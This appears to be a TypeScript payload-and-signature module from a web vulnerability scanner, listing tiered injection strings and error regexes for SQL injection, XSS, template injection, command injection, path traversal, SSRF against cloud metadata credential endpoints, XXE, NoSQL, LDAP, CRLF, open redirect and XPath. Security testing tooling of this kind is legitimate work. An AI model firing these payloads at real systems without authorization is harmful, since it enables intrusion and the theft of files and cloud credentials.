import { ScanAggressivity } from "engine";

/**
 * Central payload & signature corpus for OffensIA checks.
 *
 * Payloads are tiered so scan aggressivity controls request volume:
 *   core      → always sent (low/medium/high)
 *   extended  → sent on medium/high
 *   aggressive→ sent on high only
 *
 * Signatures are regexes used to confirm a hit with conviction.
 * Sourced/distilled from PayloadsAllTheThings, HackTricks, and field notes.
 */

export type PayloadTier = {
  core: string[];
  extended: string[];
  aggressive: string[];
};

export function tiered(tier: PayloadTier, aggr: ScanAggressivity): string[] {
  switch (aggr) {
    case ScanAggressivity.LOW:
      return tier.core;
    case ScanAggressivity.MEDIUM:
      return [...tier.core, ...tier.extended];
    case ScanAggressivity.HIGH:
      return [...tier.core, ...tier.extended, ...tier.aggressive];
    default:
      return tier.core;
  }
}

/* ------------------------------------------------------------------ SQLi */

export const SQLI_BREAK = {
  core: ["'", '"', "`", "\\"],
  extended: ["')", "';", "';--", "')) OR 1=1--", "'--", '"--', "' OR '1'='1"],
  aggressive: [
    "' OR 1=1-- -",
    "\" OR 1=1-- -",
    "') OR ('1'='1",
    "'||'",
    "'+'",
    "1' ORDER BY 50-- -",
    "0x27",
  ],
} satisfies PayloadTier;

export const SQLI_ERROR_SIGNATURES: RegExp[] = [
  /You have an error in your SQL syntax/i,
  /warning:\s*mysqli?_/i,
  /MySqlException/i,
  /valid MySQL result/i,
  /com\.mysql\.jdbc/i,
  /MySQLSyntaxErrorException/i,
  /check the manual that corresponds to your (MySQL|MariaDB) server/i,
  /PostgreSQL.{0,20}ERROR/i,
  /pg_query\(\)/i,
  /pg_exec\(\)/i,
  /PSQLException/i,
  /org\.postgresql\.util/i,
  /unterminated quoted string/i,
  /Unclosed quotation mark after the character string/i,
  /Microsoft OLE DB Provider for SQL Server/i,
  /Incorrect syntax near/i,
  /ODBC SQL Server Driver/i,
  /SQLServer JDBC Driver/i,
  /com\.microsoft\.sqlserver\.jdbc/i,
  /ORA-\d{5}/i,
  /Oracle error/i,
  /quoted string not properly terminated/i,
  /SQLITE_ERROR/i,
  /sqlite3\.OperationalError/i,
  /SQLite\/JDBCDriver/i,
  /unrecognized token/i,
  /SQL syntax.*MariaDB/i,
  /DB2 SQL error/i,
  /Sybase message/i,
];

// Boolean-blind differential pairs (TRUE should match baseline, FALSE should diverge)
export const SQLI_BOOLEAN_PAIRS: { trueP: string; falseP: string }[] = [
  { trueP: "' AND '1'='1", falseP: "' AND '1'='2" },
  { trueP: '" AND "1"="1', falseP: '" AND "1"="2' },
  { trueP: " AND 1=1", falseP: " AND 1=2" },
  { trueP: "' AND '1'='1'-- -", falseP: "' AND '1'='2'-- -" },
  { trueP: ") AND (1=1", falseP: ") AND (1=2" },
];

// Time-based (DBMS → payloads asking for ~DELAY seconds)
export const SQLI_TIME_PAYLOADS = (secs: number): { dbms: string; payload: string }[] => [
  { dbms: "MySQL", payload: `' OR SLEEP(${secs})-- -` },
  { dbms: "MySQL", payload: `"-SLEEP(${secs})-"` },
  { dbms: "MySQL", payload: `' AND SLEEP(${secs}) AND '1'='1` },
  { dbms: "PostgreSQL", payload: `'; SELECT pg_sleep(${secs})-- -` },
  { dbms: "PostgreSQL", payload: `' OR pg_sleep(${secs})-- -` },
  { dbms: "MSSQL", payload: `'; WAITFOR DELAY '0:0:${secs}'-- -` },
  { dbms: "MSSQL", payload: `' WAITFOR DELAY '0:0:${secs}'-- -` },
  { dbms: "Oracle", payload: `' OR DBMS_PIPE.RECEIVE_MESSAGE('a',${secs}) IS NOT NULL-- -` },
  { dbms: "Oracle", payload: `' OR 1=DBMS_PIPE.RECEIVE_MESSAGE('a',${secs})-- -` },
];

/* ------------------------------------------------------------------- XSS */

export const XSS_HTML_CONTEXT = {
  core: [
    '"><img src=x onerror=alert(1)>',
    '"><svg onload=alert(1)>',
    "'><svg/onload=alert(1)>",
  ],
  extended: [
    '"><script>alert(1)</script>',
    '"><details open ontoggle=alert(1)>',
    '"><body onload=alert(1)>',
    '"><iframe src=javascript:alert(1)>',
    '"><video><source onerror=alert(1)>',
    '"><input autofocus onfocus=alert(1)>',
    '"><marquee onstart=alert(1)>',
  ],
  aggressive: [
    '"><img src=x onerror=alert`1`>',
    '"><svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    '"><math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',
    "javascript:alert(1)",
    '"><object data=javascript:alert(1)>',
    '"><a href=javascript:alert(1)>x</a>',
    '"><form><button formaction=javascript:alert(1)>x',
  ],
} satisfies PayloadTier;

export const XSS_ATTR_CONTEXT = {
  core: ['" onfocus=alert(1) autofocus x="', "' onfocus=alert(1) autofocus x='"],
  extended: ['" onmouseover=alert(1) x="', '"><svg onload=alert(1)>', "'-alert(1)-'"],
  aggressive: ['" onpointerdown=alert(1) x="', "`-alert(1)-`", "');alert(1)//"],
} satisfies PayloadTier;

export const XSS_JS_CONTEXT = {
  core: ["'-alert(1)-'", "';alert(1)//", '";alert(1)//'],
  extended: ["`${alert(1)}`", "</script><script>alert(1)</script>", "\\'-alert(1)//"],
  aggressive: ["*/alert(1)/*", "}alert(1);{", "'-alert(1)-'//"],
} satisfies PayloadTier;

// A dummy harmless probe to detect WAF vs. encoding behaviour without alert()
export const XSS_WAF_PROBE = '"><z0ffn xyz=a()>';

/* ------------------------------------------------------------------ SSTI */

export const SSTI_MATH: { payload: string; expected: string; engine: string }[] = [
  { payload: "{{1337*1331}}", expected: "1779547", engine: "Jinja2/Twig" },
  { payload: "${1337*1331}", expected: "1779547", engine: "FreeMarker/JSP-EL" },
  { payload: "#{1337*1331}", expected: "1779547", engine: "Pug/Ruby" },
  { payload: "<%= 1337*1331 %>", expected: "1779547", engine: "ERB" },
  { payload: "{1337*1331}", expected: "1779547", engine: "Smarty" },
  { payload: "[[${1337*1331}]]", expected: "1779547", engine: "Thymeleaf" },
  { payload: "#set($x=1337*1331)$x", expected: "1779547", engine: "Velocity" },
  { payload: "@(1337*1331)", expected: "1779547", engine: "Razor" },
  { payload: "{{= 1337*1331 }}", expected: "1779547", engine: "EJS/Underscore" },
  { payload: "${{1337*1331}}", expected: "1779547", engine: "Handlebars/generic" },
];

export const SSTI_ERROR_SIGNATURES: RegExp[] = [
  /jinja2\.exceptions/i,
  /TemplateSyntaxError/i,
  /TemplateAssertionError/i,
  /UndefinedError/i,
  /Twig_Error/i,
  /Twig\\Error/i,
  /freemarker\.(template|core)/i,
  /FreeMarker template error/i,
  /velocity/i,
  /org\.apache\.velocity/i,
  /Smarty(_Compiler)?/i,
  /Smarty: Syntax error/i,
  /ActionView::Template::Error/i,
  /nunjucks/i,
  /mako\.exceptions/i,
  /pug:/i,
  /Error: .*\bejs\b/i,
  /Handlebars/i,
];

/* --------------------------------------------------------- Command Injection */

export const CMDI_UNIX = {
  core: [";id", "|id", "&&id", "`id`", "$(id)"],
  extended: [
    ";cat /etc/passwd",
    "|cat /etc/passwd",
    "&&cat /etc/passwd",
    "%0acat /etc/passwd",
    "';id;'",
    '";id;"',
    "\nid\n",
  ],
  aggressive: [
    ";uname -a",
    "|uname -a",
    "$(uname${IFS}-a)",
    ";cat${IFS}/etc/passwd",
    "||id",
    ";printenv",
  ],
} satisfies PayloadTier;

export const CMDI_WIN = {
  core: ["&whoami", "|whoami", "&&whoami"],
  extended: [
    "&type %SYSTEMROOT%\\win.ini",
    "|type %SYSTEMROOT%\\win.ini",
    "&ipconfig",
    "&systeminfo",
  ],
  aggressive: [
    "|powershell -c get-process",
    "&net user",
    "&dir",
    "&echo %USERNAME%",
  ],
} satisfies PayloadTier;

export const CMDI_UNIX_TIME = ["; sleep 6", "| sleep 6", "&& sleep 6", "`sleep 6`", "$(sleep 6)", "%0asleep 6"];
export const CMDI_WIN_TIME = ["& ping -n 7 127.0.0.1", "| ping -n 7 127.0.0.1", "& timeout /t 6"];

export const CMDI_SIGNATURES: RegExp[] = [
  /root:.*:0:0:/,
  /uid=\d+\(.*?\)\s+gid=\d+/,
  /\[fonts\]/i,
  /Windows IP Configuration/i,
  /Volume Serial Number is/i,
  /Linux \S+ \d+\.\d+/,
  /Directory of C:\\/i,
];

/* --------------------------------------------------------- Path Traversal / LFI */

export const TRAVERSAL = {
  core: [
    "../../../../../../etc/passwd",
    "../../../../../../etc/passwd%00",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "/etc/passwd",
  ],
  extended: [
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "/var/www/../../etc/passwd",
    "file:///etc/passwd",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
  ],
  aggressive: [
    "..%c0%af..%c0%af..%c0%afetc/passwd",
    "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "/proc/self/environ",
    "/proc/self/cmdline",
    "....\\\\....\\\\....\\\\windows\\\\win.ini",
    "WEB-INF/web.xml",
  ],
} satisfies PayloadTier;

export const TRAVERSAL_SIGNATURES: RegExp[] = [
  /root:.*:0:0:/,
  /\[(fonts|extensions|mci)\]/i,
  /\[boot loader\]/i,
  /<\/web-app>/i,
  /daemon:.*:\/usr\/sbin/i,
  /# localhost name resolution/i,
];

export const LFI_PHP_B64 = /^[A-Za-z0-9+/]{40,}={0,2}$/; // base64 body from php filter

/* ------------------------------------------------------------------ SSRF */

export const SSRF_TARGETS = {
  core: [
    "http://127.0.0.1/",
    "http://localhost/",
    "http://169.254.169.254/latest/meta-data/",
  ],
  extended: [
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://127.0.0.1:22/",
    "http://127.0.0.1:3306/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
  ],
  aggressive: [
    "http://[0:0:0:0:0:ffff:169.254.169.254]/latest/meta-data/",
    "http://0251.0376.0251.0376/latest/meta-data/",
    "http://2852039166/latest/meta-data/",
    "http://0xa9.0xfe.0xa9.0xfe/latest/meta-data/",
    "http://169.254.169.254.nip.io/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "http://100.100.100.200/latest/meta-data/", // Alibaba
    "http://169.254.169.254/metadata/v1/", // DigitalOcean
  ],
} satisfies PayloadTier;

export const SSRF_SIGNATURES: RegExp[] = [
  /ami-id|instance-id|instance-type|local-hostname|public-keys/i,
  /iam\/security-credentials/i,
  /"AccessKeyId"|"SecretAccessKey"|"Token"/,
  /computeMetadata|metadata\.google/i,
  /"compute"|"network"\s*:/i,
  /SSH-2\.0-/,
  /mysql_native_password|caching_sha2_password/i,
  /ecs\/.*\/role|RAM|STS/i,
];

/* ------------------------------------------------------------------- XXE */

export const XXE_PAYLOADS = (marker: string): string[] => [
  `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY ${marker} SYSTEM "file:///etc/passwd">]><r>&${marker};</r>`,
  `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY ${marker} SYSTEM "file:///c:/windows/win.ini">]><r>&${marker};</r>`,
  `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY ${marker} SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><r>&${marker};</r>`,
  `<?xml version="1.0"?><!DOCTYPE r [<!ELEMENT r ANY><!ENTITY ${marker} SYSTEM "file:///etc/hostname">]><r>&${marker};</r>`,
];

export const XXE_SIGNATURES: RegExp[] = [
  /root:.*:0:0:/,
  /\[(fonts|extensions)\]/i,
  /daemon:.*:\/usr\/sbin/i,
  /SAXParseException/i,
  /XMLSyntaxError/i,
  /lxml\.etree/i,
  /simplexml_load/i,
  /DOMDocument/i,
  /org\.xml\.sax/i,
  /xmlParseEntityRef/i,
  /DOCTYPE is disallowed/i,
];

/* --------------------------------------------------------------- NoSQL */

export const NOSQL_PAYLOADS = {
  core: ["[$ne]=", "[$gt]=", "'||'1'=='1"],
  extended: ['{"$ne":null}', '{"$gt":""}', "[$regex]=.*", "';return true;var a='", "[$where]=1"],
  aggressive: ['{"$ne":1}', '{"$where":"sleep(5000)"}', "[$nin][]=", "', $where: '1==1", '{"username":{"$gt":""},"password":{"$gt":""}}'],
} satisfies PayloadTier;

export const NOSQL_SIGNATURES: RegExp[] = [
  /MongoError/i,
  /MongoDB/i,
  /BSON/i,
  /\$where/i,
  /CastError.*ObjectId/i,
  /E11000 duplicate key/i,
];

/* ----------------------------------------------------------------- LDAP */

export const LDAP_PAYLOADS = {
  core: ["*", "*)(&", "*))%00"],
  extended: ["*)(uid=*))(|(uid=*", ")(cn=*", "*)(|(objectclass=*", "admin*)((|userPassword=*)"],
  aggressive: ["*/*", "*(|(mail=*))", "*)(uid=*))(|(uid=*)", "%28%7C%28uid%3D%2A"],
} satisfies PayloadTier;

export const LDAP_SIGNATURES: RegExp[] = [
  /javax\.naming/i,
  /LDAPException/i,
  /com\.sun\.jndi\.ldap/i,
  /ldap_search/i,
  /Invalid DN syntax/i,
  /No such object/i,
  /Bad search filter/i,
  /supplied argument is not a valid ldap/i,
];

/* ----------------------------------------------------------------- CRLF */

export const CRLF_PAYLOADS = (marker: string): string[] => [
  `%0d%0a${marker}: 1`,
  `%0a${marker}: 1`,
  `%E5%98%8A%E5%98%8D${marker}: 1`, // unicode CRLF bypass
  `\r\n${marker}: 1`,
  `%0d%0aSet-Cookie:${marker}=1`,
];

/* --------------------------------------------------------- Open Redirect */

export const OPEN_REDIRECT = {
  core: ["//oai-oob.example", "https://oai-oob.example", "/\\oai-oob.example"],
  extended: [
    "//oai-oob.example/%2f..",
    "\\/\\/oai-oob.example",
    "///oai-oob.example",
    "////oai-oob.example",
    "https:oai-oob.example",
    "//oai-oob.example@trusted",
  ],
  aggressive: [
    "/%09/oai-oob.example",
    "/%2f%2foai-oob.example",
    "https://trusted.%E3%80%82oai-oob.example",
    "javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "//oai-oob%E3%80%82example",
  ],
} satisfies PayloadTier;

/* ----------------------------------------------------------------- XPath */

export const XPATH_PAYLOADS = {
  core: ["'", '"', "' or '1'='1", "' and '1'='2"],
  extended: ["*/*", "count(//*)", "' or 1=1 or ''='", "x' or name()='username' or 'x'='y"],
  aggressive: ["')]|//*|//*[('", "' or substring(//user[1]/password,1,1)='a", "'] | //user/*['"],
} satisfies PayloadTier;

export const XPATH_SIGNATURES: RegExp[] = [
  /XPathException/i,
  /MS\.Internal\.Xml/i,
  /Unknown error in XPath/i,
  /org\.apache\.xpath/i,
  /xmlXPathEval/i,
  /SimpleXMLElement::xpath/i,
  /Expression must evaluate to a node-set/i,
  /A closing bracket expected/i,
  /javax\.xml\.xpath/i,
];
